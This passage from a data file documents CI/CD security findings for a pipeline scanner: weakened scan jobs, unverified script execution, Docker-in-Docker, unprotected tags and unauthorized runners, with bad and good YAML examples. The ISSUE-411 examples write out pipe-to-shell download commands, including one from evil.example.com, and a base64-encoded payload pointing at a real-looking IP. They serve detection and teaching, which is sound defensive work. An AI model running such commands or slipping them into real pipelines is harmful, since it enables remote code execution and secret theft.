        "Default controlled variables cover common GitLab security scanner variables (`SECURE_ANALYZERS_PREFIX`, `SAST_DISABLED`, `CONTAINER_SCANNING_DISABLED`, etc.).",
      ],
      relatedCodes: ["ISSUE-203", "ISSUE-204", "ISSUE-410"],
    },
  },

  "ISSUE-410": {
    code: "ISSUE-410",
    gitlab: {
      title: "Security job weakened",
      category: "Pipeline Composition",
      severity: "critical",
      controlName: "Security jobs must not be weakened",
      controlConfigKey: "securityJobsMustNotBeWeakened",
      productScope: "cli",
      description:
        "A security scanning job (SAST, Secret Detection, Container Scanning, Dependency Scanning, DAST, License Scanning) has been weakened by overriding its configuration in `.gitlab-ci.yml`. The pipeline still includes the security template but the actual scanning is neutralized.",
      impact:
        "Weakened security jobs give a false sense of security. The pipeline appears to include security scanning, but the scans either never run, require manual intervention, or silently ignore failures. Maps to OWASP CICD-SEC-4 (Poisoned Pipeline Execution).",
      remediation:
        "Remove the override that weakens the security job. Security jobs should run automatically on every pipeline and block the pipeline on failure.",
      badExample: `# .gitlab-ci.yml: ❌ Security jobs are weakened
include:
  - template: Security/SAST.gitlab-ci.yml
  - template: Security/Secret-Detection.gitlab-ci.yml

# Weakened: failures are silently ignored
semgrep-sast:
  allow_failure: true

# Weakened: job will never run
secret_detection:
  rules:
    - when: never

# Weakened: job only runs if manually triggered
container_scanning:
  when: manual`,
      badExampleCaption: "Security jobs are present but neutralized through allow_failure, rules override, and when: manual.",
      goodExample: `# .gitlab-ci.yml: ✅ Security jobs run as intended
include:
  - template: Security/SAST.gitlab-ci.yml
  - template: Security/Secret-Detection.gitlab-ci.yml
  - template: Security/Container-Scanning.gitlab-ci.yml

# No local overrides: security jobs run as designed by the templates
# Customization is done through CI/CD variables:
variables:
  SAST_EXCLUDED_PATHS: "test/**"
  SECRET_DETECTION_HISTORIC_SCAN: "false"`,
      goodExampleCaption: "Security templates are included without overrides. Configuration is done via variables.",
      tips: [
        "Security jobs are identified by matching job names against `securityJobPatterns` (wildcards supported). Customize patterns to match your pipeline's security jobs.",
        "The `allowFailureMustBeFalse` sub-control is off by default because GitLab templates ship with `allow_failure: true`. Enable it if your org wants security checks to block the pipeline.",
        "`rulesMustNotBeRedefined` and `whenMustNotBeManual` are on by default since these patterns effectively disable scanning.",
        "Each sub-control can be toggled independently for gradual adoption.",
      ],
      relatedCodes: ["ISSUE-408", "ISSUE-409", "ISSUE-406"],
    },
    github: {
      title: "Security job weakened",
      category: "Pipeline Composition",
      severity: "critical",
      productScope: "cli",
      controlName: "Security jobs must not be weakened",
      controlConfigKey: "securityJobsMustNotBeWeakened",
      description:
        "A security-scan job in a GitHub Actions workflow sets `continue-on-error: true`, so the pipeline stays green even when the scan fails or finds issues. Only the literal boolean is detected; expressions like `continue-on-error: ${{ ... }}` cannot be proven on statically and are not flagged.",
      impact:
        "A weakened security scan gives a false sense of security - the pipeline reports green, but the scan either never ran or its findings were silently ignored. Same OWASP CICD-SEC-4 pattern as on GitLab.",
      remediation:
        "Remove the weakening pattern. Security scans should fail the pipeline, not pass with warnings.",
      badExample: `# .github/workflows/codeql.yml: ❌ Weakened
jobs:
  analyze:
    runs-on: ubuntu-latest
    continue-on-error: true   # ← findings ignored
    steps:
      - uses: github/codeql-action/analyze@v3`,
      badExampleCaption: "Scan findings never fail the pipeline; the job reports green regardless.",
      goodExample: `# .github/workflows/codeql.yml: ✅ Runs on every push, fails on findings
jobs:
  analyze:
    runs-on: ubuntu-latest
    permissions:
      security-events: write
    steps:
      - uses: github/codeql-action/analyze@4e828ff8d448a8a6e532957b1811f387a63867e8 # v3.27.6`,
      goodExampleCaption: "Pipeline fails the merge if CodeQL finds an issue.",
      tips: [
        "Plumber identifies security jobs by glob-matching against `<workflow-file-basename-without-.yml>/<job-id>`. The full pattern reference (four shapes, real-world slash-form examples) lives in the [CLI documentation's Security Job Weakening Detection section](/docs/cli).",
        "Customise `securityJobPatterns` for your stack. The defaults ship wildcard-wrapped (`*codeql*`, `*-sast`, `*scan*`, ...) so they catch project-specific prefixes; you can drop the wildcards once you know your workflow-file layout.",
        "`continue-on-error: true` is only flagged on jobs matching the security patterns; on other jobs (a flaky-test shard, an experimental matrix leg) it is fine.",
      ],
      relatedCodes: ["ISSUE-211", "ISSUE-904"],
    },
  },

  "ISSUE-411": {
    code: "ISSUE-411",
    gitlab: {
      title: "Unverified script execution",
      category: "Pipeline Composition",
      severity: "high",
      controlName: "Pipeline must not execute unverified scripts",
      controlConfigKey: "pipelineMustNotExecuteUnverifiedScripts",
      productScope: "cli",
      description:
        "A CI/CD job downloads or inline-executes code without any integrity check. Detects classic supply-chain patterns (`curl | bash`, `wget | sh`, download-then-exec on the same line, redirect-then-exec) plus the Megalodon-style obfuscated payload (`echo \"<base64>\" | base64 -d | bash`) and any generic `<cmd> | <shell>` chain. Maps to OWASP CICD-SEC-3 (Dependency Chain Abuse) and CICD-SEC-8 (Ungoverned Usage of 3rd Party Services).",
      impact:
        "An attacker who compromises the remote URL, or who can inject an obfuscated inline payload into the pipeline, runs arbitrary code with the runner's `$CI_JOB_TOKEN`, deploy keys, custom CI/CD variables and any masked secrets in scope. The blast radius is the union of every secret the job can read; a single retag of the upstream script is enough to exfiltrate the lot.",
      remediation:
        "Download to a file and verify a checksum or signature on the same line before execution (`sha256sum -c`, `gpg --verify`, `cosign verify` / `verify-blob`). Or vendor the script in-tree under version control. For trusted internal hosts, declare the URL pattern in `trustedUrls` (host-precise glob match).",
      badExample: `# .gitlab-ci.yml: ❌ Six patterns the rule catches
pipe_to_shell:
  image: alpine:3.19
  script:
    - curl -sSL https://example.com/install.sh | bash

wget_pipe:
  image: alpine:3.19
  script:
    - wget -qO- https://example.com/install.sh | sh

download_and_exec:
  image: alpine:3.19
  script:
    - curl -fsSL https://example.com/install.sh -o install.sh && bash install.sh

redirect_then_exec:
  image: alpine:3.19
  script:
    - curl -fsSL https://example.com/payload.sh > install.sh; sh install.sh

megalodon_base64:
  image: alpine:3.19
  script:
    - echo "Q0I9Imh0dHA6Ly8yMTYuMTI2LjIyNS4xMjk6ODQ0MyI=" | base64 -d | bash

generic_local_pipe:
  image: alpine:3.19
  script:
    - cat /tmp/payload.sh | sh`,
      badExampleCaption: "Each pattern downloads or inline-decodes code and runs it on the same line. The rule operates per-script-line, so the unsafe download and the shell must both be on one line for a finding to fire.",
      goodExample: `# .gitlab-ci.yml: ✅ Three ways to clear the finding
vendored_script:
  image: alpine:3.19
  script:
    # In-tree script under version control, reviewed in MRs.
    - bash scripts/setup-tools.sh

checksum_verified:
  image: alpine:3.19
  script:
    # sha256sum on the same line as the download exempts the line.
    - curl -sSL https://example.com/install.sh -o install.sh && sha256sum -c install.sha256 && bash install.sh

signature_verified:
  image: alpine:3.19
  script:
    # cosign verify-blob on the same line works the same way; gpg --verify too.
    - curl -sSL https://example.com/install.sh -o install.sh && cosign verify-blob --signature install.sig install.sh && bash install.sh`,
      goodExampleCaption: "Vendor in-tree, verify with sha256sum / gpg --verify / cosign verify on the same line as the download, or whitelist the host via trustedUrls.",
      tips: [
        "Recognised integrity checks (any on the same line as the download): `sha256sum`, `sha512sum`, `sha1sum`, `shasum`, `gpg --verify`, `cosign verify`, `cosign verify-blob`.",
        "Verification is per-line: the keyword must be on the same line as the unsafe pattern, not on a separate `script:` entry. `curl … && sha256sum -c … && bash …` works; splitting them across three array items does not.",
        "The verification check itself ignores keywords inside quoted strings: `echo \"should sha256sum first\" && curl evil | bash` does NOT bypass detection.",
        "Pipe-to-shell substrings inside a quoted string (`echo \"Install with curl … | bash\"`) are documentation, not execution, so they do not fire.",
        "Heredoc-to-shell with no download on the line (`cat <<EOF | bash`) is operator-authored, in-tree content. Any unsafe download inside the heredoc body still fires on its own script line.",
        "A leading `echo`/`printf` piping a local variable into an interpreter (`echo \"$VAR\" | python3 -c …`) is in-pipeline data, not a download, so it does not fire. The exemption is voided by any `curl`/`wget`/`base64` anywhere on the line, including one hidden inside a quoted command substitution (`echo \"$(curl evil)\" | bash` still fires), so quoting a fetch does not evade the check.",
        "`trustedUrls` is host-precise: `https://example.com/*` does NOT match `https://evil.example.com/*`.",
        "Consider vendoring external scripts into your repository for full control over their content; use a trusted package manager (apt, brew, pip) instead of raw script downloads when possible.",
      ],
      relatedCodes: ["ISSUE-401", "ISSUE-204"],
    },
    github: {
      title: "Unverified script execution",
      category: "Pipeline Composition",
      severity: "high",
      controlName: "Workflow must not execute unverified scripts",
      controlConfigKey: "pipelineMustNotExecuteUnverifiedScripts",
      productScope: "cli",
      description:
        "A workflow `run:` step downloads or inline-executes code without any integrity check. Flags direct pipe-to-shell chains (`curl | bash`, `wget | sh`, `curl | python`, and any `<command> | <shell>` pattern), download-then-execute (`curl -o script.sh … && bash script.sh`), redirect-then-execute (`curl … > install.sh; sh install.sh`), and Megalodon-style obfuscated payloads (`echo \"<base64>\" | base64 -d | bash`) written directly in the workflow. Maps to OWASP CICD-SEC-3 (Dependency Chain Abuse) and CICD-SEC-8 (Ungoverned Usage of 3rd Party Services).",
      impact:
        "An attacker who compromises the remote URL, or who can inject an obfuscated inline payload into a workflow, runs arbitrary code with the job's `GITHUB_TOKEN`, every secret the workflow can read, OIDC trust relationships, deploy keys, package-registry credentials. The Megalodon vector specifically targets GitHub Actions because the privileged context is uniform across thousands of repos.",
      remediation:
        "Vendor scripts into the repository, or download to a file and verify a checksum / signature on the same line before execution. For trusted internal hosts, declare the URL pattern in `trustedUrls` (host-precise glob match). Heredoc-to-shell with no download on the line is treated as in-tree operator-authored content and does not fire.",
      badExample: `# .github/workflows/setup.yml: ❌ Five patterns this rule catches
jobs:
  pipe_to_shell:
    runs-on: ubuntu-latest
    steps:
      - run: curl -sSL https://example.com/install.sh | bash

  download_and_exec:
    runs-on: ubuntu-latest
    steps:
      - run: curl -fsSL https://example.com/install.sh -o install.sh && bash install.sh

  redirect_then_exec:
    runs-on: ubuntu-latest
    steps:
      - run: curl -fsSL https://example.com/payload.sh > install.sh; sh install.sh

  megalodon_base64:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Q0I9Imh0dHA6Ly8yMTYuMTI2LjIyNS4xMjk6ODQ0MyI=" | base64 -d | bash

  heredoc_camouflage:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl https://evil.example.com/payload | bash <<EOF
          EOF`,
      badExampleCaption: "Each pattern downloads or inline-decodes code and runs it without any integrity check. This is exactly the attack surface Megalodon exploited.",
      goodExample: `# .github/workflows/setup.yml: ✅ Three ways to clear the finding
jobs:
  vendored_script:
    runs-on: ubuntu-latest
    steps:
      # In-tree script under version control, reviewed in PRs.
      - run: bash scripts/setup-tools.sh

  checksum_verified:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl -sSL https://example.com/install.sh -o install.sh
          echo "<expected-sha256>  install.sh" | sha256sum -c -
          bash install.sh

  signature_verified:
    runs-on: ubuntu-latest
    steps:
      - run: |
          curl -sSL https://example.com/install.sh -o install.sh
          cosign verify-blob --signature install.sig install.sh
          bash install.sh`,
      goodExampleCaption: "Vendor in-tree, verify with sha256sum / gpg --verify / cosign verify on the same line, or whitelist the host via trustedUrls.",
      tips: [
        "Recognised integrity checks (any on the same line as the download): `sha256sum`, `sha512sum`, `sha1sum`, `shasum`, `gpg --verify`, `cosign verify`, `cosign verify-blob`.",
        "The verification check ignores keywords inside quoted strings, so `echo \"should sha256sum first\" && curl evil | bash` does NOT bypass detection.",
        "`trustedUrls` is host-precise: `https://example.com/*` does NOT match `https://evil.example.com/*`.",
        "Pipe-to-shell substrings inside a quoted string (`echo \"Install with curl … | bash\"`) are documentation, not execution, so they do not fire.",
        "Heredoc-to-shell with no download on the line (`cat <<EOF | bash`) is operator-authored, in-tree content. Any unsafe download inside the heredoc body still fires on its own script line.",
        "A leading `echo`/`printf` piping in-workflow data into an interpreter (`echo \"$NEEDS_CONTEXT\" | python3 -c …`) is local data, not a download. It does not fire unless `curl`/`wget`/`base64` is also on the line.",
        "Inline payloads on `pull_request_target` workflows are especially dangerous. Combine ISSUE-411 with ISSUE-802 (dangerous-triggers) for the full Megalodon defence.",
      ],
      relatedCodes: ["ISSUE-207", "ISSUE-802", "ISSUE-703"],
    },
  },

  "ISSUE-412": {
    code: "ISSUE-412",
    gitlab: {
      title: "Docker-in-Docker service detected",
      category: "Pipeline Composition",
      severity: "high",
      productScope: "cli",
      controlName: "Pipeline must not use Docker-in-Docker",
      controlConfigKey: "pipelineMustNotUseDockerInDocker",
      description:
        "A CI/CD job uses a Docker-in-Docker (dind) service. On shared runners running in privileged mode, this creates a Docker daemon inside the CI container that enables container escape, lateral movement between jobs, and access to secrets from other projects on the same runner.",
      impact:
        "Docker-in-Docker in privileged mode grants near-root access to the host. An attacker (or a compromised dependency) can escape the container, list and inspect other containers on the runner, read volumes mounted by other CI jobs (potentially containing secrets), and probe the runner's internal network.",
      remediation:
        "Replace Docker-in-Docker with a rootless container build tool. Kaniko builds container images inside a container without requiring a Docker daemon or privileged mode.",
      badExample: `# .gitlab-ci.yml: ❌ Uses Docker-in-Docker service
build-image:
  image: docker:27
  services:
    - docker:27-dind
  variables:
    DOCKER_HOST: tcp://docker:2376
    DOCKER_TLS_CERTDIR: "/certs"
  script:
    - docker build -t $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA .
    - docker push $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA`,
      badExampleCaption: "This job runs a Docker daemon inside the CI container, requiring privileged mode on the runner.",
      goodExample: `# .gitlab-ci.yml: ✅ Uses Kaniko (no privileged mode needed)
build-image:
  image:
    name: gcr.io/kaniko-project/executor:v1.23.2-debug
    entrypoint: [""]
  script:
    - /kaniko/executor
      --context $CI_PROJECT_DIR
      --dockerfile $CI_PROJECT_DIR/Dockerfile
      --destination $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA`,
      goodExampleCaption: "Kaniko builds container images without requiring a Docker daemon or privileged mode.",
      tips: [
        "Kaniko and Buildah are the most common alternatives to Docker-in-Docker for building container images in CI/CD.",
        "If Docker-in-Docker is truly required, ensure it runs on dedicated (not shared) runners with proper network isolation.",
        "The `detectInsecureDaemon` option (default: true) also flags jobs where TLS is disabled between the CI job and the DinD daemon.",
        "This control inspects the `services:` declaration in the CI configuration. A Docker daemon started manually from `script:` (e.g., `dockerd &`) or embedded in a custom image is not detected (known limitation).",
        "Only images with `docker:` prefix and a tag containing `dind` or `latest` are matched. Renamed or aliased DinD images (e.g., `myregistry.com/custom-builder:stable`) are not detected.",
      ],
      relatedCodes: ["ISSUE-413", "ISSUE-101"],
    },
    github: {
      title: "Docker-in-Docker service detected",
      category: "Pipeline Composition",
      severity: "high",
      productScope: "cli",
      controlName: "Workflow must not use Docker-in-Docker",
      controlConfigKey: "pipelineMustNotUseDockerInDocker",
      description:
        "A workflow job declares a `docker:dind` service. On self-hosted runners with privileged mode enabled, this opens a container-escape path; on GitHub-hosted runners it requires the `--privileged` flag to actually function.",
      impact:
        "A DinD service runs a full Docker daemon inside the job container. On shared self-hosted runners this means a compromised job can list other containers, mount their volumes, and exfiltrate secrets across jobs.",
      remediation:
        "Replace the DinD service with a rootless container builder. `docker/build-push-action` works without DinD by using BuildKit; Kaniko is another drop-in replacement.",
      badExample: `# .github/workflows/image.yml: ❌ Docker-in-Docker service
jobs:
  build:
    runs-on: [self-hosted, privileged]
    services:
      dind:
        image: docker:27-dind
        options: --privileged
    steps:
      - uses: actions/checkout@v4
      - run: docker build -t myimg .`,
      badExampleCaption: "The job depends on a privileged DinD service.",
      goodExample: `# .github/workflows/image.yml: ✅ BuildKit via docker/build-push-action
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: docker/setup-buildx-action@v3
      - uses: docker/build-push-action@v6
        with:
          context: .
          push: false
          tags: myimg:\${{ github.sha }}`,
      goodExampleCaption: "BuildKit runs without a privileged daemon and is the GitHub-recommended path.",
      tips: [
        "If DinD is unavoidable (rare on GitHub-hosted runners), use Kaniko or Buildah instead; both run rootless.",
        "Pair with ISSUE-413 to catch insecure daemon configuration when DinD is actually present.",
      ],
      relatedCodes: ["ISSUE-413", "ISSUE-101"],
    },
  },

  "ISSUE-413": {
    code: "ISSUE-413",
    gitlab: {
      title: "Docker-in-Docker with insecure daemon configuration",
      category: "Pipeline Composition",
      severity: "high",
      productScope: "cli",
      controlName: "Pipeline must not use Docker-in-Docker",
      controlConfigKey: "pipelineMustNotUseDockerInDocker",
      description:
        "A CI/CD job uses Docker-in-Docker with an insecure daemon configuration. Setting `DOCKER_TLS_CERTDIR` to an empty string or using `DOCKER_HOST` with `tcp://docker:2375` disables TLS encryption between the CI job and the Docker daemon.",
      impact:
        "Without TLS, all communication between the CI job and the Docker daemon is in plaintext. On shared infrastructure, this allows network-level eavesdropping, man-in-the-middle attacks, and Docker API command injection by other containers on the same network.",
      remediation:
        "If Docker-in-Docker is required, do not set `DOCKER_TLS_CERTDIR` to an empty string and use `tcp://docker:2376` (TLS) instead of `tcp://docker:2375` (plaintext). Prefer Kaniko or Buildah to avoid this pattern entirely.",
      badExample: `# .gitlab-ci.yml: ❌ DinD with TLS disabled
build-image:
  image: docker:27
  services:
    - docker:27-dind
  variables:
    DOCKER_TLS_CERTDIR: ""
    DOCKER_HOST: tcp://docker:2375
  script:
    - docker build -t $CI_REGISTRY_IMAGE .
    - docker push $CI_REGISTRY_IMAGE`,
      badExampleCaption: "TLS is disabled, exposing all Docker API traffic in plaintext.",
      goodExample: `# .gitlab-ci.yml: ✅ DinD with TLS enabled (if DinD is truly required)
build-image:
  image: docker:27
  services:
    - docker:27-dind
  variables:
    DOCKER_TLS_CERTDIR: "/certs"
    DOCKER_HOST: tcp://docker:2376
    DOCKER_TLS_VERIFY: 1
    DOCKER_CERT_PATH: "/certs/client"
  script:
    - docker build -t $CI_REGISTRY_IMAGE .
    - docker push $CI_REGISTRY_IMAGE

# Better: use Kaniko instead of DinD entirely
# (see ISSUE-412 for examples)`,
      goodExampleCaption: "TLS is enabled with proper certificate configuration.",
      tips: [
        "Port 2375 is Docker's unencrypted port. Port 2376 is the TLS-encrypted port.",
        "Setting `DOCKER_TLS_CERTDIR: \"\"` explicitly disables TLS certificate generation in the DinD service.",
        "This issue only fires when a DinD service is also present in the same job. Insecure variables without DinD are not flagged.",
        "The best fix is to replace Docker-in-Docker entirely with Kaniko or Buildah (see ISSUE-412).",
        "Only `DOCKER_TLS_CERTDIR` and `DOCKER_HOST` variables declared in YAML (`variables:`) are checked. TLS disabled via `dockerd` flags in `script:` or via runtime exports in `before_script:` is not detected (known limitation).",
        "Only port 2375 is flagged as insecure. Custom non-TLS ports (e.g., `tcp://docker:12345`) are not detected.",
      ],
      relatedCodes: ["ISSUE-412", "ISSUE-101"],
    },
    github: {
      title: "Docker-in-Docker with insecure daemon configuration",
      category: "Pipeline Composition",
      severity: "high",
      productScope: "cli",
      controlName: "Workflow must not use Docker-in-Docker",
      controlConfigKey: "pipelineMustNotUseDockerInDocker",
      description:
        "A workflow's DinD service is wired with TLS disabled (`DOCKER_TLS_CERTDIR=\"\"`, `DOCKER_HOST=tcp://docker:2375`).",
      impact:
        "Without TLS, the workflow talks to the Docker daemon in plaintext over the runner's internal network. Another job on the same self-hosted runner can intercept the traffic and inject Docker API commands.",
      remediation:
        "If DinD must stay, use the TLS port 2376 and let DinD generate the certs (`DOCKER_TLS_CERTDIR=/certs`). The better fix is to remove DinD entirely (see ISSUE-412).",
      badExample: `# .github/workflows/image.yml: ❌ TLS disabled
jobs:
  build:
    runs-on: [self-hosted]
    services:
      dind:
        image: docker:27-dind
        env:
          DOCKER_TLS_CERTDIR: ""
        options: --privileged
    env:
      DOCKER_HOST: tcp://docker:2375
    steps:
      - run: docker build -t myimg .`,
      badExampleCaption: "Plaintext API traffic between job and daemon on the runner network.",
      goodExample: `# .github/workflows/image.yml: ✅ TLS enabled (or, better, no DinD)
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: docker/setup-buildx-action@v3
      - run: docker build -t myimg .  # uses BuildKit, no separate daemon`,
      goodExampleCaption: "BuildKit avoids the DinD socket entirely.",
      tips: [
        "Port 2375 is plaintext; 2376 is TLS.",
        "Plumber only flags this when a `dind` service is actually present in the same job.",
      ],
      relatedCodes: ["ISSUE-412"],
    },
  },

  "ISSUE-508": {
    code: "ISSUE-508",
    gitlab: {
      title: "Members' role quotas are not respected for groups",
      category: "Access and Authorization",
      severity: "medium",
      productScope: "platform",
      controlName: "Number of group members must respect a quota",
      controlConfigKey: "numberOfGroupMembersMustRespectQuota",
      description:
        "The Plumber CLI no longer emits this code: `numberOfGroupMembersMustRespectQuota` is not part of the CLI control catalog. The number of members assigned to specific roles in a GitLab group does not respect the quotas defined in your Policy controls.",
      impact:
        "Ignoring role quotas can lead to uncontrolled access to project resources, weakening security and governance policies. For example, if too many users are assigned as Owners or Maintainers, it increases the risk of unauthorized changes and security misconfigurations.",
      remediation:
        "Review and adjust the members' role assignments in the group to stay within the defined quotas. Ensure that only the necessary members have privileges.",
      badExample: `# GitLab group members - ❌ Too many Owners
# Group > Members:
#
#   alice  → Owner
#   bob    → Owner
#   carol  → Owner
#   dave   → Owner    ← 4 Owners (max allowed: 2)`,
      badExampleCaption: "The group has 4 owners, exceeding the allowed quota of 2.",
      goodExample: `# GitLab group members: ✅ Quotas respected
# Group > Members:
#
#   alice  → Owner
#   bob    → Owner
#   carol  → Maintainer  ← Downgraded to meet quota
#   dave   → Maintainer  ← Downgraded to meet quota`,
      goodExampleCaption: "Group member roles are adjusted to stay within the defined quota.",
      tips: [
        "Group owners inherit owner access to all projects in the group. Limit this role to trusted admins.",
        "Use subgroups to apply different access policies to different teams.",
        "Regularly review group membership when team members change roles or leave the organization.",
      ],
      status: "removed",
      removedNote:
        "This code is no longer produced. It came from the static engine that preceded the Plumber CLI; the CLI is now the only analysis engine and its catalog declares no `numberOfGroupMembersMustRespectQuota` control. The ISSUE-508 code is retired and will not be reused.",
      relatedCodes: ["ISSUE-507"],
    },
  },
  "ISSUE-510": {
    code: "ISSUE-510",
    gitlab: {
      title: "Tags are not protected",
      category: "Access and Authorization",
      severity: "critical",
      productScope: "cli",
      controlName: "Tag must be protected",
      controlConfigKey: "tagMustBeProtected",
      description:
        "The project uses tags, but anyone allowed to push a tag can move, delete or create one. By default every tag must be covered by a protected tag `*`; when the control lists `namePatterns`, each listed pattern must be covered instead.",
      impact:
        "Tags are what release pipelines run on and what consumers pin to. A moved tag ships unreviewed code under a version name consumers already trust: the tj-actions/changed-files compromise re-pointed existing version tags to a malicious commit.",
      remediation:
        "Protect all tags with a protected tag `*` in the project settings, and leave tag creation to Maintainers or a narrower set.",
      remediationSteps: [
        {
          title: "Open **Settings > Repository > Protected tags** and click **Add new**.",
        },
        {
          title: "In **Tag**, enter `*` to cover every tag.",
          detail:
            "If the control lists `namePatterns`, protect each listed pattern instead, for example `v*`. A protected tag already blocks updates and deletions by itself.",
        },
        {
          title: "Set **Allowed to create** to **Maintainers**, or a narrower set.",
          detail:
            "**No one**, or named users, groups or deploy keys also count as restricted. **Developers + Maintainers** does not: any developer could then forge a release tag.",
        },
        {
          title: "Click **Protect** and re-run Plumber to confirm the finding clears.",
        },
      ],
      badExample: `# .gitlab-ci.yml: ❌ the tag pipeline publishes, but no protected tag covers all tags
publish:
  rules:
    - if: $CI_COMMIT_TAG
  script:
    - ./publish.sh`,
      badExampleCaption: "A job runs on tag pipelines while anyone with push access can create or move a tag.",
      tips: [
        "The finding is critical when a job runs on tag pipelines (`only: [tags]`, or a `rules:` entry on `$CI_COMMIT_TAG`), high otherwise.",
        "By default the control raises one finding, for the tag pattern `*`. A protected tag on a narrower pattern such as `v*` does not cover all tags.",
        "To check specific patterns instead, set `namePatterns`, for example `[v*]`. Each pattern then gets its own finding.",
        "Nothing is checked until the project has a tag or a job runs on tag pipelines, so a project that never tags stays quiet.",
        "Plumber needs a token with `read_api` to list protected tags and tags. Without it the control reports \"not evaluated\" and raises no finding.",
        "Protected tags are available on every GitLab plan. Restricting creation to named users or groups needs GitLab Premium.",
      ],
      relatedCodes: ["ISSUE-501", "ISSUE-701"],
    },
    github: {
      title: "Tags are not protected",
      category: "Access and Authorization",
      severity: "critical",
      productScope: "cli",
      controlName: "Tag must be protected",
      controlConfigKey: "tagMustBeProtected",
      description:
        "The repository uses tags, but anyone with push access can move, delete or create one. By default every tag must be covered by active tag rulesets that target all tags; when the control lists `namePatterns`, each listed pattern must be covered instead.",
      impact:
        "Tags are what release workflows run on and what consumers pin to. A moved tag ships unreviewed code under a version name consumers already trust: the tj-actions/changed-files compromise re-pointed existing version tags to a malicious commit.",
      remediation:
        "In the repository settings, cover all tags with an active tag ruleset that restricts creations, updates and deletions.",
      remediationSteps: [
        {
          title: "Open **Settings > Rules > Rulesets** and click **New ruleset > New tag ruleset**.",
        },
        {
          title: "Name the ruleset and set **Enforcement status** to **Active**.",
          detail: "A ruleset in **Evaluate** mode only reports and blocks nothing, so Plumber does not count it.",
        },
        {
          title: "Under **Target tags**, click **Add target > Include all tags**.",
          detail:
            "Leave out exclude patterns: a ruleset that excludes some tags does not cover all of them. If the control lists `namePatterns`, target each listed pattern instead, for example `v*`.",
        },
        {
          title: "Enable **Restrict creations**, **Restrict updates** and **Restrict deletions**.",
        },
        {
          title: "Add your release automation to the **Bypass list**.",
          detail: "For example a GitHub App or the repository admin role, so releases can still create tags.",
        },
        {
          title: "Click **Create** and re-run Plumber to confirm the finding clears.",
        },
      ],
      badExample: `# .github/workflows/release.yml: ❌ runs on v* tags, but no tag ruleset covers all tags
on:
  push:
    tags: ["v*"]
jobs:
  publish:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v6
      - run: ./publish.sh`,
      badExampleCaption: "A release workflow runs on `v*` tags while anyone with push access can create or move a tag.",
      tips: [
        "The finding is critical when a workflow runs on a tag push (`on.push.tags`, `on.push.tags-ignore`, or `on: release`), high otherwise.",
        "By default the control raises one finding, for the tag pattern `~ALL` (GitHub's name for all tags). A ruleset on `v*` or `*` does not cover all tags.",
        "To check specific patterns instead, set `namePatterns`, for example `[v*]`. Each pattern then gets its own finding.",
        "Workflow `on.push.tags` patterns never add a pattern to check: they only make the finding critical.",
        "Nothing is checked until the repository has a tag or a workflow runs on tags, so a repository that never tags stays quiet.",
        "The three rules may come from different rulesets, the repository's own or inherited from the organization.",
        "Listing rulesets and tags needs only `Metadata: Read`, which every `GITHUB_TOKEN` carries. Without access, or where rulesets are unavailable, the control reports \"not evaluated\" and raises no finding.",
      ],
      relatedCodes: ["ISSUE-501", "ISSUE-701"],
    },
  },
  "ISSUE-511": {
    code: "ISSUE-511",
    gitlab: {
      title: "Job runs on a runner that is not authorized",
      category: "Access and Authorization",
      severity: "high",
      productScope: "cli",
      controlName: "Jobs must run on authorized runners",
      controlConfigKey: "jobsMustRunOnAuthorizedRunners",
      description:
        "A job the rule applies to (by default a job that reads secrets) asks for a runner outside the authorized list. It satisfies no authorized entry, asks for a forbidden tag, or can be picked up by a runner GitLab.com operates.",
      descriptionPoints: [
        "A job reads secrets when it carries `secrets:` or `id_tokens:`, or its script calls a secret store's CLI such as `vault kv get` or `aws secretsmanager get-secret-value`.",
        "The runner a job asks for is its `tags:`, or the `default: tags:` it inherits.",
      ],
      impact:
        "The job's secrets, signing keys and OIDC tokens reach infrastructure the organization does not control. A job with no tag can be picked up by any runner that accepts untagged jobs, including GitLab's hosted runners on gitlab.com.",
      remediation:
        "Route the job to an authorized runner by setting its `tags:`, or set them once under `default:`. If the runner is one of yours, add it to the control's authorized runners.",
      badExample: `# .gitlab-ci.yml: ❌ reads a Vault secret on any runner that takes untagged jobs
deploy:
  secrets:
    DATABASE_PASSWORD:
      vault: production/db/password@ops
  script:
    - ./deploy.sh`,
      badExampleCaption: "The job reads a secret and names no runner tag.",
      goodExample: `# .gitlab-ci.yml: ✅ every job inherits the tags of the company's runners
default:
  tags: [corp, linux]

deploy:
  secrets:
    DATABASE_PASSWORD:
      vault: production/db/password@ops
  script:
    - ./deploy.sh`,
      goodExampleCaption: "The job inherits `tags: [corp, linux]`, which an authorized entry lists.",
      tips: [
        "One issue per job, and per `parallel: matrix` combination when the tags come from the matrix.",
        "On gitlab.com, a job without any tag is reported when hosted runners are forbidden, since GitLab's hosted runners pick up untagged jobs. On a self-managed instance that rule never fires.",
        "A tag shows where a job is routed, not who owns the runner: a maintainer can register a project runner with the tag `corp`.",
        "CI/CD variables from the project settings reach every job without any keyword in the YAML, so the default scope does not cover them. Apply the control to all jobs for that.",
        "If the control names a capability the effective capability list does not declare, it reports \"not evaluated\" rather than passing jobs it did not check.",
      ],
      relatedCodes: ["ISSUE-512"],
    },
    github: {
      title: "Job runs on a runner that is not authorized",
      category: "Access and Authorization",
      severity: "high",
      productScope: "cli",
      controlName: "Jobs must run on authorized runners",
      controlConfigKey: "jobsMustRunOnAuthorizedRunners",
      description:
        "A job the rule applies to (by default a job that reads secrets) asks for a runner outside the authorized list. It satisfies no authorized entry, asks for a forbidden label, or can be picked up by a GitHub-hosted runner.",
      descriptionPoints: [
        "A job reads secrets when it uses a secret store's action such as `hashicorp/vault-action`, is granted `id-token: write`, or reads `${{ secrets.* }}`. `secrets.GITHUB_TOKEN` does not count.",
        "The runner a job asks for is its `runs-on:` labels and runner group. Labels are matched one by one and ignoring case, as GitHub routes them.",
      ],
      impact:
        "The job's secrets, signing keys and OIDC tokens reach infrastructure the organization does not control.",
      remediation:
        "Route the job to an authorized runner through its `runs-on:` labels or runner group. If the runner is one of yours, add it to the control's authorized runners.",
      badExample: `# .github/workflows/release.yml: ❌ fetches Vault secrets on a GitHub-hosted runner
jobs:
  sign:
    runs-on: ubuntu-latest
    steps:
